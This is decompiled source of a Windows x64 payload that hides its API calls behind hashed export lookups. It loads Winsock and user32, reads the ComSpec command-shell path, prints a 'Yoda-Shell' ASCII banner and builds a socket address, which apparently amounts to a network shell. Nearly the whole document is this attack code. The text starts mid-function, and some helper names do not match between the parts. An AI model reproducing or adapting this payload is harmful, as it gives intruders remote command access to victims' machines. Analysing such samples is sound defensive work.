    if (*(_WORD *)(v163 + (unsigned __int64)v164 + 24) == 523) {
      v165 = *(_DWORD *)(v163 + (unsigned __int64)v164 + 136);
      if (v165 != 0) {
        v166 = v163 + v165;
        v167 = (int *)(v166 + 24);
        v168 = (int *)(v166 + 32);
        v169 = (unsigned int)*v168;
        for (v170 = (unsigned int)*v167; v170 != 0; v170--) {
          v171 = part2_FUN_18000853f(v163, v170, v169);
          if ((((unsigned int)v171 << 24 | (unsigned int)v171 >> 8) << 27 | ((unsigned int)v171 << 24 | (unsigned int)v171 >> 8) >> 5) + ((((unsigned int)v161 << 22 | (unsigned int)v161 >> 10) << 29 | ((unsigned int)v161 << 22 | (unsigned int)v161 >> 10) >> 3) + (unsigned int)v162) == 0xeafcf3e) {
            goto LAB_180044870_160;
          }
        }
      }
    }
    v160 = v160->f_0;
  }
LAB_180044870_160:
  v172 = v163 + v165;
  v173 = (int *)(v172 + 36);
  v174 = (int *)(v172 + 28);
  v175 = (int *)(v163 + (((unsigned __int64)v170 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v163 + (v170 * 2 + (unsigned __int64)(unsigned int)*v173) - 2)) * 4 + (unsigned __int64)(unsigned int)*v174));
  v176 = (*(code *)(__int64)(v163 + (unsigned __int64)(unsigned int)*v175))(0, 0,(__int64)&frame + 0x878, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v177 = frame.f_10;
  v178 = frame.f_18;
  if ((int)v176 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  sub_1800445ad();
  frame.f_18 = v178;
  frame.f_10 = v177;
  sub_180050caf(2);
  v179 = (void **)SECOND_GIVEN();
  v180 = *(void **)((__int64)v179[3] + 0x20);
  while (true) {
    v181 = part1_FUN_18000853f(v180,&v182,&v183);
    v184 = *(_DWORD *)(v183 + 60);
    if (*(_WORD *)(v183 + (unsigned __int64)v184 + 24) == 523) {
      v185 = *(_DWORD *)(v183 + (unsigned __int64)v184 + 136);
      if (v185 != 0) {
        v186 = v183 + v185;
        v187 = (int *)(v186 + 24);
        v188 = (int *)(v186 + 32);
        v189 = (unsigned int)*v188;
        for (v190 = (unsigned int)*v187; v190 != 0; v190--) {
          v191 = part2_FUN_18000853f(v183, v190, v189);
          if ((((unsigned int)v191 << 24 | (unsigned int)v191 >> 8) << 27 | ((unsigned int)v191 << 24 | (unsigned int)v191 >> 8) >> 5) + ((((unsigned int)v181 << 22 | (unsigned int)v181 >> 10) << 29 | ((unsigned int)v181 << 22 | (unsigned int)v181 >> 10) >> 3) + (unsigned int)v182) == -0x127c1646) {
            goto LAB_180044870_178;
          }
        }
      }
    }
    v180 = v180->f_0;
  }
LAB_180044870_178:
  v192 = v183 + v185;
  v193 = (int *)(v192 + 36);
  v194 = (int *)(v192 + 28);
  v195 = (int *)(v183 + (((unsigned __int64)v190 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v183 + (v190 * 2 + (unsigned __int64)(unsigned int)*v193) - 2)) * 4 + (unsigned __int64)(unsigned int)*v194));
  v196 = (*(code *)(__int64)(v183 + (unsigned __int64)(unsigned int)*v195))(0, 0, 6, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v197 = frame.f_10;
  v198 = frame.f_18;
  *(__int64 *)frame.f_70 = (int)v196;
  if ((int)v196 == -1) {
    UNRECOVERED();
  }
  frame.f_8d8 = 2;
  frame.f_8dc = 0;
  frame.f_8da = 14597;
  frame.f_18 = v198;
  frame.f_10 = v197;
  sub_180050caf((__int64)(int)v196);
  v199 = (void **)SECOND_GIVEN();
  v200 = *(void **)((__int64)v199[3] + 0x20);
  while (true) {
    v201 = part1_FUN_18000853f(v200,&v202,&v203);
    v204 = *(_DWORD *)(v203 + 60);
    if (*(_WORD *)(v203 + (unsigned __int64)v204 + 24) == 523) {
      v205 = *(_DWORD *)(v203 + (unsigned __int64)v204 + 136);
      if (v205 != 0) {
        v206 = v203 + v205;
        v207 = (int *)(v206 + 24);
        v208 = (int *)(v206 + 32);
        v209 = (unsigned int)*v208;
        for (v210 = (unsigned int)*v207; v210 != 0; v210--) {
          v211 = part2_FUN_18000853f(v203, v210, v209);
          if ((((unsigned int)v211 << 24 | (unsigned int)v211 >> 8) << 27 | ((unsigned int)v211 << 24 | (unsigned int)v211 >> 8) >> 5) + ((((unsigned int)v201 << 22 | (unsigned int)v201 >> 10) << 29 | ((unsigned int)v201 << 22 | (unsigned int)v201 >> 10) >> 3) + (unsigned int)v202) == 0x6737dbc2) {
            goto LAB_180044870_196;
          }
        }
      }
    }
    v200 = v200->f_0;
  }
LAB_180044870_196:
  v212 = v203 + v205;
  v213 = (int *)(v212 + 36);
  v214 = (int *)(v212 + 28);
  v215 = (int *)(v203 + (((unsigned __int64)v210 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v203 + (v210 * 2 + (unsigned __int64)(unsigned int)*v213) - 2)) * 4 + (unsigned __int64)(unsigned int)*v214));
  v216 = (*(code *)(__int64)(v203 + (unsigned __int64)(unsigned int)*v215))(0, 0, 16, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  frame.f_78 = (int)v216;
  if ((int)v216 != 0) {
    UNRECOVERED();
  }
  sub_180050caf(0xfffffff5LL);
  v217 = (void **)SECOND_GIVEN();
  v218 = *(void **)((__int64)v217[3] + 0x20);
  while (true) {
    v219 = part1_FUN_18000853f(v218,&v220,&v221);
    v222 = *(_DWORD *)(v221 + 60);
    if (*(_WORD *)(v221 + (unsigned __int64)v222 + 24) == 523) {
      v223 = *(_DWORD *)(v221 + (unsigned __int64)v222 + 136);
      if (v223 != 0) {
        v224 = v221 + v223;
        v225 = (int *)(v224 + 24);
        v226 = (int *)(v224 + 32);
        v227 = (unsigned int)*v226;
        for (v228 = (unsigned int)*v225; v228 != 0; v228--) {
          v229 = part2_FUN_18000853f(v221, v228, v227);
          if ((((unsigned int)v229 << 24 | (unsigned int)v229 >> 8) << 27 | ((unsigned int)v229 << 24 | (unsigned int)v229 >> 8) >> 5) + ((((unsigned int)v219 << 22 | (unsigned int)v219 >> 10) << 29 | ((unsigned int)v219 << 22 | (unsigned int)v219 >> 10) >> 3) + (unsigned int)v220) == 0x53cabb18) {
            goto LAB_180044870_213;
          }
        }
      }
    }
    v218 = v218->f_0;
  }
LAB_180044870_213:
  v230 = v221 + v223;
  v231 = (int *)(v230 + 36);
  v232 = (int *)(v230 + 28);
  v233 = (int *)(v221 + (((unsigned __int64)v228 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v221 + (v228 * 2 + (unsigned __int64)(unsigned int)*v231) - 2)) * 4 + (unsigned __int64)(unsigned int)*v232));
  v234 = (*(code *)(__int64)(v221 + (unsigned __int64)(unsigned int)*v233))();
  frame.f_8 = v234;
  *(int *)&frame = 0;
  if (v234 == -1) {
    UNRECOVERED();
  }
  sub_180050caf(v234);
  v235 = (void **)SECOND_GIVEN();
  v236 = *(void **)((__int64)v235[3] + 0x20);
  while (true) {
    v237 = part1_FUN_18000853f(v236,&v238,&v239);
    v240 = *(_DWORD *)(v239 + 60);
    if (*(_WORD *)(v239 + (unsigned __int64)v240 + 24) == 523) {
      v241 = *(_DWORD *)(v239 + (unsigned __int64)v240 + 136);
      if (v241 != 0) {
        v242 = v239 + v241;
        v243 = (int *)(v242 + 24);
        v244 = (int *)(v242 + 32);
        v245 = (unsigned int)*v244;
        for (v246 = (unsigned int)*v243; v246 != 0; v246--) {
          v247 = part2_FUN_18000853f(v239, v246, v245);
          if ((((unsigned int)v247 << 24 | (unsigned int)v247 >> 8) << 27 | ((unsigned int)v247 << 24 | (unsigned int)v247 >> 8) >> 5) + ((((unsigned int)v237 << 22 | (unsigned int)v237 >> 10) << 29 | ((unsigned int)v237 << 22 | (unsigned int)v237 >> 10) >> 3) + (unsigned int)v238) == 0x5dcb5d71) {
            goto LAB_180044870_231;
          }
        }
      }
    }
    v236 = v236->f_0;
  }
LAB_180044870_231:
  v248 = v239 + v241;
  v249 = (int *)(v248 + 36);
  v250 = (int *)(v248 + 28);
  v251 = (int *)(v239 + (((unsigned __int64)v246 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v239 + (v246 * 2 + (unsigned __int64)(unsigned int)*v249) - 2)) * 4 + (unsigned __int64)(unsigned int)*v250));
  (*(code *)(__int64)(v239 + (unsigned __int64)(unsigned int)*v251))(0, 0, 3586,&frame);
  sub_180021fba();
  sub_180050caf(*(__int64 *)frame.f_70);
  v252 = (void **)SECOND_GIVEN();
  v253 = *(void **)((__int64)v252[3] + 0x20);
  while (true) {
    v254 = part1_FUN_18000853f(v253,&v255,&v256);
    v257 = *(_DWORD *)(v256 + 60);
    if (*(_WORD *)(v256 + (unsigned __int64)v257 + 24) == 523) {
      v258 = *(_DWORD *)(v256 + (unsigned __int64)v257 + 136);
      if (v258 != 0) {
        v259 = v256 + v258;
        v260 = (int *)(v259 + 24);
        v261 = (int *)(v259 + 32);
        v262 = (unsigned int)*v261;
        for (v263 = (unsigned int)*v260; v263 != 0; v263--) {
          v264 = part2_FUN_18000853f(v256, v263, v262);
          if ((((unsigned int)v264 << 24 | (unsigned int)v264 >> 8) << 27 | ((unsigned int)v264 << 24 | (unsigned int)v264 >> 8) >> 5) + ((((unsigned int)v254 << 22 | (unsigned int)v254 >> 10) << 29 | ((unsigned int)v254 << 22 | (unsigned int)v254 >> 10) >> 3) + (unsigned int)v255) == -0xc71649) {
            goto LAB_180044870_247;
          }
        }
      }
    }
    v253 = v253->f_0;
  }
LAB_180044870_247:
  v265 = v256 + v258;
  v266 = (int *)(v265 + 36);
  v267 = (int *)(v265 + 28);
  v268 = (int *)(v256 + (((unsigned __int64)v263 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v256 + (v263 * 2 + (unsigned __int64)(unsigned int)*v266) - 2)) * 4 + (unsigned __int64)(unsigned int)*v267));
  v269 = frame.f_0;
  (*(code *)(__int64)(v256 + (unsigned __int64)(unsigned int)*v268))(0, 0, 0, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v270 = *(__int64 *)frame.f_70;
  frame.f_0 = v269;
  sub_180050caf(v270);
  v271 = (void **)SECOND_GIVEN();
  v272 = *(void **)((__int64)v271[3] + 0x20);
  while (true) {
    v273 = part1_FUN_18000853f(v272,&v274,&v275);
    v276 = *(_DWORD *)(v275 + 60);
    if (*(_WORD *)(v275 + (unsigned __int64)v276 + 24) == 523) {
      v277 = *(_DWORD *)(v275 + (unsigned __int64)v276 + 136);
      if (v277 != 0) {
        v278 = v275 + v277;
        v279 = (int *)(v278 + 24);
        v280 = (int *)(v278 + 32);
        v281 = (unsigned int)*v280;
        v282 = (unsigned int)*v279;
        while (v282 != 0) {
          v283 = part2_FUN_18000853f(v275, v282, v281);
          v282--;
          if ((((unsigned int)v283 << 24 | (unsigned int)v283 >> 8) << 27 | ((unsigned int)v283 << 24 | (unsigned int)v283 >> 8) >> 5) + ((((unsigned int)v273 << 22 | (unsigned int)v273 >> 10) << 29 | ((unsigned int)v273 << 22 | (unsigned int)v273 >> 10) >> 3) + (unsigned int)v274) == -0x1ec4138c) {
            goto LAB_180044870_263;
          }
        }
      }
    }
    v272 = v272->f_0;
  }
LAB_180044870_263:
  UNRECOVERED();
}

// function at 0x14d24, read from the machine it runs on
// a way not written: it goes where nobody can say, at 0x6080b
// a way not written: code nobody can read, at 0x2fbdc
// a way not written: it depends on a register nobody gives it
// UNRECOVERED
// function at 0x26aea, read from the machine it runs on
// a way not written: code nobody can read, at 0x1adea
// a way not written: it does not give back a register of its caller
// UNRECOVERED
// function at 0x32701, read from the machine it runs on
// a way not written: code nobody can read, at 0x2f783
// a way not written: code nobody can read, at 0x5fb07
// a way not written: code nobody can read, at 0x306b1
// a way not written: code nobody can read, at 0x61abe
// a way not written: code nobody can read, at 0x490f5
// a way not written: code nobody can read, at 0xc50e
// a way not written: code nobody can read, at 0x1fbca
// a way not written: code nobody can read, at 0x1385c
// a way not written: code nobody can read, at 0x1131e
// a way not written: code nobody can read, at 0x1adea
// a way not written: it goes where nobody can say, at 0x6080b
// a way not written: code nobody can read, at 0x47db7
// a way not written: code nobody can read, at 0x58144

static int part1_FUN_180032701(struct_9 *a1, unsigned __int8 *a2, unsigned __int8 **a3)
{
  unsigned __int8 v1;
  __int64 v2;
  unsigned __int8 *v3;
  int v4;
  unsigned __int8 *v5;

  v1 = *a2;
  v2 = a1->f_4a;
  v3 = (_BYTE *)a1->f_50;
  v4 = 0;
  while (true) {
    if ((char)*v3 < 'a') {
      v1 = *v3;
    }
    else {
      v1 = (unsigned __int8)(*v3 - 32);
    }
    if (v2 == 1) {
      break;
    }
    v2--;
    v3++;
    v4 = (((unsigned int)v4 << 22 | (unsigned int)v4 >> 10) << 29 | ((unsigned int)v4 << 22 | (unsigned int)v4 >> 10) >> 3) + (unsigned int)v1;
  }
  v5 = (_BYTE *)a1->f_20;
  *a2 = v1;
  *a3 = v5;
  return v4;
}


static int part2_FUN_180032701(_BYTE *a1, __int64 a2, unsigned int a3)
{
  unsigned __int8 *v1;
  int v2;

  v1 = a1 + *(_DWORD *)(a1 + (a2 * 4 + (unsigned __int64)a3) - 4);
  v2 = 0;
  while (*v1 != 0) {
    v2 = (((unsigned int)v2 << 24 | (unsigned int)v2 >> 8) << 27 | ((unsigned int)v2 << 24 | (unsigned int)v2 >> 8) >> 5) + (unsigned int)*v1;
    v1++;
  }
  return v2;
}


void sub_180032701(_QWORD a1, _QWORD a2, _QWORD a3, _QWORD a4)
{
  typedef struct {
    __int64 f_0;
    __int64 f_8;
    __int64 f_10;
    __int64 f_18;
    __int64 f_20;
    __int64 f_28;
    __int64 f_30;
    __int64 f_38;
    __int64 f_40;
    __int64 f_48;
    unsigned __int8 unknown_50[32];
    __int64 f_70;
    int f_78;
    unsigned __int8 unknown_7c[2044];
    int f_878;
    unsigned __int8 unknown_87c[4];
    __int64 f_880;
    int f_888;
    unsigned __int8 unknown_88c[4];
    __int64 f_890;
    __int64 f_898;
    unsigned __int8 unknown_8a0[32];
    int f_8c0;
    unsigned __int8 unknown_8c4[20];
    unsigned __int16 f_8d8;
    unsigned __int16 f_8da;
    int f_8dc;
    unsigned __int8 unknown_8e0[1192];
  } LocalFrame;
  void **v1;
  struct_9 *v2;
  int v3;
  unsigned __int8 v4;
  unsigned __int8 *v5;
  unsigned int v6;
  unsigned int v7;
  unsigned __int8 *v8;
  int *v9;
  int *v10;
  unsigned int v11;
  __int64 v12;
  int v13;
  unsigned __int8 *v14;
  int *v15;
  int *v16;
  int *v17;
  __int64 v18;
  void **v19;
  struct_9 *v20;
  int v21;
  unsigned __int8 v22;
  unsigned __int8 *v23;
  unsigned int v24;
  unsigned int v25;
  unsigned __int8 *v26;
  int *v27;
  int *v28;
  unsigned int v29;
  __int64 v30;
  int v31;
  unsigned __int8 *v32;
  int *v33;
  int *v34;
  int *v35;
  __int64 v36;
  __int64 v37;
  __int64 v38;
  void **v39;
  struct_9 *v40;
  int v41;
  unsigned __int8 v42;
  unsigned __int8 *v43;
  unsigned int v44;
  unsigned int v45;
  unsigned __int8 *v46;
  int *v47;
  int *v48;
  unsigned int v49;
  __int64 v50;
  int v51;
  unsigned __int8 *v52;
  int *v53;
  int *v54;
  int *v55;
  __int64 v56;
  __int64 v57;
  __int64 v58;
  void **v59;
  struct_9 *v60;
  int v61;
  unsigned __int8 v62;
  unsigned __int8 *v63;
  unsigned int v64;
  unsigned int v65;
  unsigned __int8 *v66;
  int *v67;
  int *v68;
  unsigned int v69;
  __int64 v70;
  int v71;
  unsigned __int8 *v72;
  int *v73;
  int *v74;
  int *v75;
  __int64 v76;
  __int64 v77;
  __int64 v78;
  void **v79;
  struct_9 *v80;
  int v81;
  unsigned __int8 v82;
  unsigned __int8 *v83;
  unsigned int v84;
  unsigned int v85;
  unsigned __int8 *v86;
  int *v87;
  int *v88;
  unsigned int v89;
  __int64 v90;
  int v91;
  unsigned __int8 *v92;
  int *v93;
  int *v94;
  int *v95;
  __int64 v96;
  __int64 v97;
  __int64 v98;
  void **v99;
  struct_9 *v100;
  int v101;
  unsigned __int8 v102;
  unsigned __int8 *v103;
  unsigned int v104;
  unsigned int v105;
  unsigned __int8 *v106;
  int *v107;
  int *v108;
  unsigned int v109;
  __int64 v110;
  int v111;
  unsigned __int8 *v112;
  int *v113;
  int *v114;
  int *v115;
  __int64 v116;
  __int64 v117;
  __int64 v118;
  void **v119;
  struct_9 *v120;
  int v121;
  unsigned __int8 v122;
  unsigned __int8 *v123;
  unsigned int v124;
  unsigned int v125;
  unsigned __int8 *v126;
  int *v127;
  int *v128;
  unsigned int v129;
  __int64 v130;
  int v131;
  unsigned __int8 *v132;
  int *v133;
  int *v134;
  int *v135;
  __int64 v136;
  __int64 v137;
  __int64 v138;
  void **v139;
  struct_9 *v140;
  int v141;
  unsigned __int8 v142;
  unsigned __int8 *v143;
  unsigned int v144;
  unsigned int v145;
  unsigned __int8 *v146;
  int *v147;
  int *v148;
  unsigned int v149;
  __int64 v150;
  int v151;
  unsigned __int8 *v152;
  int *v153;
  int *v154;
  int *v155;
  __int64 v156;
  __int64 v157;
  __int64 v158;
  void **v159;
  struct_9 *v160;
  int v161;
  unsigned __int8 v162;
  unsigned __int8 *v163;
  unsigned int v164;
  unsigned int v165;
  unsigned __int8 *v166;
  int *v167;
  int *v168;
  unsigned int v169;
  __int64 v170;
  int v171;
  unsigned __int8 *v172;
  int *v173;
  int *v174;
  int *v175;
  __int64 v176;
  __int64 v177;
  __int64 v178;
  void **v179;
  struct_9 *v180;
  int v181;
  unsigned __int8 v182;
  unsigned __int8 *v183;
  unsigned int v184;
  unsigned int v185;
  unsigned __int8 *v186;
  int *v187;
  int *v188;
  unsigned int v189;
  __int64 v190;
  int v191;
  unsigned __int8 *v192;
  int *v193;
  int *v194;
  int *v195;
  __int64 v196;
  __int64 v197;
  __int64 v198;
  void **v199;
  struct_9 *v200;
  int v201;
  unsigned __int8 v202;
  unsigned __int8 *v203;
  unsigned int v204;
  unsigned int v205;
  unsigned __int8 *v206;
  int *v207;
  int *v208;
  unsigned int v209;
  __int64 v210;
  int v211;
  unsigned __int8 *v212;
  int *v213;
  int *v214;
  int *v215;
  __int64 v216;
  void **v217;
  struct_9 *v218;
  int v219;
  unsigned __int8 v220;
  unsigned __int8 *v221;
  unsigned int v222;
  unsigned int v223;
  unsigned __int8 *v224;
  int *v225;
  int *v226;
  unsigned int v227;
  __int64 v228;
  int v229;
  unsigned __int8 *v230;
  int *v231;
  int *v232;
  int *v233;
  __int64 v234;
  void **v235;
  struct_9 *v236;
  int v237;
  unsigned __int8 v238;
  unsigned __int8 *v239;
  unsigned int v240;
  unsigned int v241;
  unsigned __int8 *v242;
  int *v243;
  int *v244;
  unsigned int v245;
  __int64 v246;
  int v247;
  unsigned __int8 *v248;
  int *v249;
  int *v250;
  int *v251;
  void **v252;
  struct_9 *v253;
  int v254;
  unsigned __int8 v255;
  unsigned __int8 *v256;
  unsigned int v257;
  unsigned int v258;
  unsigned __int8 *v259;
  int *v260;
  int *v261;
  unsigned int v262;
  __int64 v263;
  int v264;
  unsigned __int8 *v265;
  int *v266;
  int *v267;
  int *v268;
  __int64 v269;
  __int64 v270;
  void **v271;
  struct_9 *v272;
  int v273;
  unsigned __int8 v274;
  unsigned __int8 *v275;
  unsigned int v276;
  unsigned int v277;
  unsigned __int8 *v278;
  int *v279;
  int *v280;
  unsigned int v281;
  __int64 v282;
  int v283;
  LocalFrame frame;

  frame.f_8c0 = 0;
  memcpy((char *)((__int64)&frame + 0x88),"ws2_32.dll", 11);
  memcpy((char *)((__int64)&frame + 0x98),"user32.dll", 11);
  memcpy((char *)((__int64)&frame + 0x80),"ComSpec", 8);
  memcpy((char *)((__int64)&frame + 0xa8),"SYSTEMROOT", 11);
  memcpy((char *)((__int64)&frame + 0xc0),"                   ____                  \r\n                _.' :", 64);
  memcpy((char *)((__int64)&frame + 0x100),"  `._               \r\n            .-.'`.  ;   .'`.-.           \r", 64);
  memcpy((char *)((__int64)&frame + 0x140),"\n   __      / : ___\\ ;  /___ ; \\      __  \r\n ,'_ \"\"--.:__;\".-.\";", 64);
  memcpy((char *)((__int64)&frame + 0x180),": :\".-.\":__;.--\"\" _`,\r\n :' `.t\"\"--.. '<@.`;_  ',@>` ..--\"\"j.' `;", 64);
  memcpy((char *)((__int64)&frame + 0x1c0),"\r\n      `:-.._J '-.-'L__ `-- ' L_..-;'     \r\n        \"-.__ ;  .-", 64);
  memcpy((char *)((__int64)&frame + 0x200),"\"  \"-.  : __.-\"       \r\n            L ' /.------.\\ ' J          ", 64);
  memcpy((char *)((__int64)&frame + 0x240)," \r\n             \"-.   \"--\"   .-\"            \r\n            __.l\"-", 64);
  memcpy((char *)((__int64)&frame + 0x280),":_JL_;-\";.__           \r\n         .-j/'.;  ;\"\"\"\"  / .'\\\"-.      ", 64);
  memcpy((char *)((__int64)&frame + 0x2c0),"  \r\n       .' /:`. \"-.:     .-\" .';  `.      \r\n    .-\"  / ;  \"-.", 64);
  memcpy((char *)((__int64)&frame + 0x300)," \"-..-\" .-\"  :    \"-.   \r\n .+\"-.  : :      \"-.__.-\"      ;-._   ", 64);
  memcpy((char *)((__int64)&frame + 0x340),"\\  \r\n ; \\  `.; ;                    : : \"+. ; \r\n :  ;   ; ;     ", 64);
  memcpy((char *)((__int64)&frame + 0x380),"               : ;  : \\: \r\n ;  :   ; :                    ;:   ;", 64);
  memcpy((char *)((__int64)&frame + 0x3c0),"  : \r\n: \\  ;  :  ;                  : ;  /  :: \r\n;  ; :   ; :   ", 64);
  memcpy((char *)((__int64)&frame + 0x400),"               ;   :   ;: \r\n:  :  ;  :  ;                : :  ; ", 64);
  memcpy((char *)((__int64)&frame + 0x440)," : ; \r\n;\\    :   ; :                ; ;     ; ; \r\n: `.\"-;   :  ;", 64);
  memcpy((char *)((__int64)&frame + 0x480),"              :  ;    /  ; \r\n ;    -:   ; :              ;  : .-", 64);
  memcpy((char *)((__int64)&frame + 0x4c0),"\"   : \r\n :\\     \\  :  ;            : \\.-\"      : \r\n  ;`.    \\  ;", 64);
  memcpy((char *)((__int64)&frame + 0x500)," :            ;.'_..--  / ; \r\n  :  \"-.  \"-:  ;          :/.\"    ", 64);
  memcpy((char *)((__int64)&frame + 0x540),"  .'  :\r\n   \\         \\ :          ;/  __        :\r\n    \\       ", 64);
  memcpy((char *)((__int64)&frame + 0x580),".-`.\\        /t-\"\"  \":-+.   :\r\n     `.  .-\"    `l    __/ /`. :  ", 64);
  memcpy((char *)((__int64)&frame + 0x5c0),"; ; \\  ;\r\n       \\   .-\" .-\"-.-\"  .' .'j \\  /   ;/ \r\n        \\ /", 64);
  memcpy((char *)((__int64)&frame + 0x600)," .-\"   /.     .'.' ;_:'    ;  \r\n         :-\"\"-.`./-.'     /    `", 64);
  memcpy((char *)((__int64)&frame + 0x640),".___.'   \r\n               \\ `t  ._  /            \r\n             ", 64);
  memcpy((char *)((__int64)&frame + 0x680),"   \"-.t-._:'                \r\n\r\n __     _____      _            ", 64);
  memcpy((char *)((__int64)&frame + 0x6c0),"  _____ _          _ _ \r\n \\ \\   / / _ \\    | |            / ____", 64);
  memcpy((char *)((__int64)&frame + 0x700),"| |        | | |\r\n  \\ \\_/ / | | | __| | __ _ _____| (___ | |__  ", 64);
  memcpy((char *)((__int64)&frame + 0x740)," ___| | |\r\n   \\   /| | | |/ _` |/ _` |______\\___ \\| '_ \\ / _ \\ |", 64);
  memcpy((char *)((__int64)&frame + 0x780)," |\r\n    | | | |_| | (_| | (_| |      ____) | | | |  __/ | |\r\n   ", 64);
  memcpy((char *)((__int64)&frame + 0x7c0)," |_|  \\___/ \\__,_|\\__,_|     |_____/|_| |_|\\___|_|_|\r\n          ", 64);
  memcpy((char *)((__int64)&frame + 0x800),"                                             \r\n                 ", 64);
  memcpy((char *)((__int64)&frame + 0x840),"                                      \r\n", 41);
  frame.f_890 = 0;
  frame.f_898 = 0;
  sub_180050caf((__int64)&frame + 0x88);
  v1 = (void **)SECOND_GIVEN();
  v2 = *(void **)((__int64)v1[3] + 0x20);
  while (true) {
    v3 = part1_FUN_180032701(v2,&v4,&v5);
    v6 = *(_DWORD *)(v5 + 60);
    if (*(_WORD *)(v5 + (unsigned __int64)v6 + 24) == 523) {
      v7 = *(_DWORD *)(v5 + (unsigned __int64)v6 + 136);
      if (v7 != 0) {
        v8 = v5 + v7;
        v9 = (int *)(v8 + 24);
        v10 = (int *)(v8 + 32);
        v11 = (unsigned int)*v10;
        for (v12 = (unsigned int)*v9; v12 != 0; v12--) {
          v13 = part2_FUN_180032701(v5, v12, v11);
          if ((((unsigned int)v13 << 24 | (unsigned int)v13 >> 8) << 27 | ((unsigned int)v13 << 24 | (unsigned int)v13 >> 8) >> 5) + ((((unsigned int)v3 << 22 | (unsigned int)v3 >> 10) << 29 | ((unsigned int)v3 << 22 | (unsigned int)v3 >> 10) >> 3) + (unsigned int)v4) == 0x726774c) {
            goto LABEL_180044870;
          }
        }
      }
    }
    v2 = v2->f_0;
  }
LABEL_180044870:
  v14 = v5 + v7;
  v15 = (int *)(v14 + 36);
  v16 = (int *)(v14 + 28);
  v17 = (int *)(v5 + (((unsigned __int64)v12 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v5 + (v12 * 2 + (unsigned __int64)(unsigned int)*v15) - 2)) * 4 + (unsigned __int64)(unsigned int)*v16));
  v18 = (*(code *)(__int64)(v5 + (unsigned __int64)(unsigned int)*v17))(0, 0, a3, a4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  frame.f_890 = v18;
  sub_180050caf((__int64)&frame + 0x98);
  v19 = (void **)SECOND_GIVEN();
  v20 = *(void **)((__int64)v19[3] + 0x20);
  while (true) {
    v21 = part1_FUN_180032701(v20,&v22,&v23);
    v24 = *(_DWORD *)(v23 + 60);
    if (*(_WORD *)(v23 + (unsigned __int64)v24 + 24) == 523) {
      v25 = *(_DWORD *)(v23 + (unsigned __int64)v24 + 136);
      if (v25 != 0) {
        v26 = v23 + v25;
        v27 = (int *)(v26 + 24);
        v28 = (int *)(v26 + 32);
        v29 = (unsigned int)*v28;
        for (v30 = (unsigned int)*v27; v30 != 0; v30--) {
          v31 = part2_FUN_180032701(v23, v30, v29);
          if ((((unsigned int)v31 << 24 | (unsigned int)v31 >> 8) << 27 | ((unsigned int)v31 << 24 | (unsigned int)v31 >> 8) >> 5) + ((((unsigned int)v21 << 22 | (unsigned int)v21 >> 10) << 29 | ((unsigned int)v21 << 22 | (unsigned int)v21 >> 10) >> 3) + (unsigned int)v22) == 0x726774c) {
            goto LAB_180044870_33;
          }
        }
      }
    }
    v20 = v20->f_0;
  }
LAB_180044870_33:
  v32 = v23 + v25;
  v33 = (int *)(v32 + 36);
  v34 = (int *)(v32 + 28);
  v35 = (int *)(v23 + (((unsigned __int64)v30 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v23 + (v30 * 2 + (unsigned __int64)(unsigned int)*v33) - 2)) * 4 + (unsigned __int64)(unsigned int)*v34));
  v36 = (*(code *)(__int64)(v23 + (unsigned __int64)(unsigned int)*v35))(0, 0, 0, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v37 = frame.f_10;
  v38 = frame.f_18;
  frame.f_898 = v36;
  if (frame.f_890 == 0) {
    UNRECOVERED();
  }
  if (v36 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v38;
  frame.f_10 = v37;
  sub_180050caf(0);
  v39 = (void **)SECOND_GIVEN();
  v40 = *(void **)((__int64)v39[3] + 0x20);
  while (true) {
    v41 = part1_FUN_180032701(v40,&v42,&v43);
    v44 = *(_DWORD *)(v43 + 60);
    if (*(_WORD *)(v43 + (unsigned __int64)v44 + 24) == 523) {
      v45 = *(_DWORD *)(v43 + (unsigned __int64)v44 + 136);
      if (v45 != 0) {
        v46 = v43 + v45;
        v47 = (int *)(v46 + 24);
        v48 = (int *)(v46 + 32);
        v49 = (unsigned int)*v48;
        for (v50 = (unsigned int)*v47; v50 != 0; v50--) {
          v51 = part2_FUN_180032701(v43, v50, v49);
          if ((((unsigned int)v51 << 24 | (unsigned int)v51 >> 8) << 27 | ((unsigned int)v51 << 24 | (unsigned int)v51 >> 8) >> 5) + ((((unsigned int)v41 << 22 | (unsigned int)v41 >> 10) << 29 | ((unsigned int)v41 << 22 | (unsigned int)v41 >> 10) >> 3) + (unsigned int)v42) == -0x1aac5ba8) {
            goto LAB_180044870_53;
          }
        }
      }
    }
    v40 = v40->f_0;
  }
LAB_180044870_53:
  v52 = v43 + v45;
  v53 = (int *)(v52 + 36);
  v54 = (int *)(v52 + 28);
  v55 = (int *)(v43 + (((unsigned __int64)v50 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v43 + (v50 * 2 + (unsigned __int64)(unsigned int)*v53) - 2)) * 4 + (unsigned __int64)(unsigned int)*v54));
  v56 = (*(code *)(__int64)(v43 + (unsigned __int64)(unsigned int)*v55))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v57 = frame.f_10;
  v58 = frame.f_18;
  frame.f_70 = v56;
  if (v56 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
